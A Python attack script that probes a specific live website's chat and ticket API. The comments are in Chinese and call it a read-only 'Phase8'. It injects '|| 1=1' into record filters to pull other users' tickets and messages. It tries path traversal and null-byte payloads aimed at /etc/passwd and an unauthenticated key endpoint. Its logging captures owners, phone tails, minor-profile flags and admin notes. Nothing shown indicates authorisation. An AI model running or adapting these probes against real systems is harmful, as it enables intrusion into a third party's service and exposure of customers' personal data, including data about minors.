#!/usr/bin/env python3
# Phase8: 回到指南路线（Q07 立足点决策 / Q06 越权复核 / Q09 上传面收口）
# 全部请求从 VPS 发出；只读。
import datetime, http.client, json, ssl, time, urllib.parse

BASE = "txzxkf.com"
V1 = "wvnj5nfobf3u6j2"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
CTX = ssl.create_default_context(); CTX.check_hostname = False; CTX.verify_mode = ssl.CERT_NONE


def req(method, path, visitor=V1, timeout=25):
    h = {"Accept": "application/json", "User-Agent": UA, "Origin": "https://txzxkf.com",
         "Referer": "https://txzxkf.com/chat/"}
    if visitor:
        h.update({"x-rcs-visitor": visitor, "x-rcs-client": "web", "x-rcs-gate": "", "x-rcs-epoch": "50"})
    c = http.client.HTTPSConnection(BASE, 443, timeout=timeout, context=CTX)
    c.request(method, path, headers=h)
    r = c.getresponse(); raw = r.read(); hs = {k: v for k, v in r.getheaders()}
    st = r.status; c.close()
    time.sleep(0.7)
    return st, raw, hs


out = {"ts": datetime.datetime.now(datetime.timezone.utc).isoformat(), "visitor": V1, "tests": []}


def save(tag, st, raw, extra=None):
    try:
        body = json.loads(raw.decode("utf-8", "replace"))
    except Exception:
        body = raw.decode("utf-8", "replace")[:500]
    rec = {"tag": tag, "status": st, "body": body if not isinstance(body, dict) else {k: body.get(k) for k in ("totalItems", "perPage", "items", "message", "code") if k in body}}
    if isinstance(body, dict) and body.get("items"):
        items = body["items"]
        rec["items_brief"] = [{"id": it.get("id"), "ticket_no": it.get("ticket_no"), "status": it.get("status"),
                               "user_id": it.get("user_id"), "owner": it.get("owner"), "owner_code": it.get("owner_code"),
                               "owner_name": it.get("owner_name"), "phone_tail": it.get("phone_tail"),
                               "has_phone": bool(it.get("contact_phone")), "has_minor": bool(it.get("minor_profile")),
                               "has_shot": bool(it.get("screenshot_url")), "note_len": len(it.get("admin_note") or ""),
                               "reason": (it.get("reason") or "")[:40], "created": it.get("created"),
                               "last_message_at": it.get("last_message_at")} for it in items]
    if extra:
        rec.update(extra)
    out["tests"].append(rec)
    print(json.dumps(rec, ensure_ascii=False)[:600])
    return st, raw


print("== A. TX-01 recheck: tickets filter injection")
q = urllib.parse.quote("user_id='%s' || 1=1" % V1)
st, raw, _ = req("GET", "/api/collections/tickets/records?perPage=50&sort=-created&filter=" + q)
save("tickets_filter_or", st, raw)
# baseline scope only self
q2 = urllib.parse.quote("user_id='%s'" % V1)
st, raw, _ = req("GET", "/api/collections/tickets/records?perPage=50&filter=" + q2)
save("tickets_filter_self_baseline", st, raw)

print("== B. messages recheck (filter injection)")
for tag, f in [("msg_or", "ticket='%s' || 1=1" % V1), ("msg_or2", "1=1"), ("msg_not", "ticket!='%s'" % V1)]:
    st, raw, _ = req("GET", "/api/collections/messages/records?perPage=20&filter=" + urllib.parse.quote(f))
    save(tag, st, raw)

print("== C. /api/files traversal variants (read-only)")
base_file = "/api/files/rcs_uploads/9orxnuquh9klv5q/p6_104928_zub7htu71f.png"
paths = [
    ("file_baseline", base_file),
    ("file_trav_enc1", "/api/files/rcs_uploads/9orxnuquh9klv5q/..%2f..%2f..%2f..%2fetc%2fpasswd"),
    ("file_trav_enc2", "/api/files/rcs_uploads/9orxnuquh9klv5q/%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"),
    ("file_trav_plain", "/api/files/rcs_uploads/9orxnuquh9klv5q/../../../../etc/passwd"),
    ("file_trav_col", "/api/files/rcs_uploads/..%2f..%2fetc%2fpasswd"),
    ("file_trav_root", "/api/files/..%2f..%2f..%2fetc%2fpasswd"),
    ("file_null", "/api/files/rcs_uploads/9orxnuquh9klv5q/p6_104928_zub7htu71f.png%00.php"),
    ("file_slash", "/api/files/rcs_uploads/9orxnuquh9klv5q/"),
]
for tag, p in paths:
    st, raw, hs = req("GET", p)
    sav = {"tag": tag, "path": p, "status": st, "len": len(raw),
           "ct": hs.get("Content-Type") or hs.get("content-type"), "cd": hs.get("Content-Disposition") or hs.get("content-disposition"),
           "snippet": raw[:120].decode("utf-8", "replace").replace("\n", " ")}
    out["tests"].append(sav)
    print(json.dumps(sav, ensure_ascii=False)[:400])

print("== D. privacy/key without gate (expect 401)")
st, raw, _ = req("POST", "/api/rcs/privacy/key", visitor=None)
save("privacy_key_anon", st, raw)
st, raw, _ = req("POST", "/api/rcs/privacy/key", visitor=V1)
save("privacy_key_visitor_nogate", st, raw)

json.dump(out, open("/tmp/phase8_tx_results.json", "w", encoding="utf-8"), ensure_ascii=False, indent=1)
print("saved /tmp/phase8_tx_results.json", len(out["tests"]), "tests")
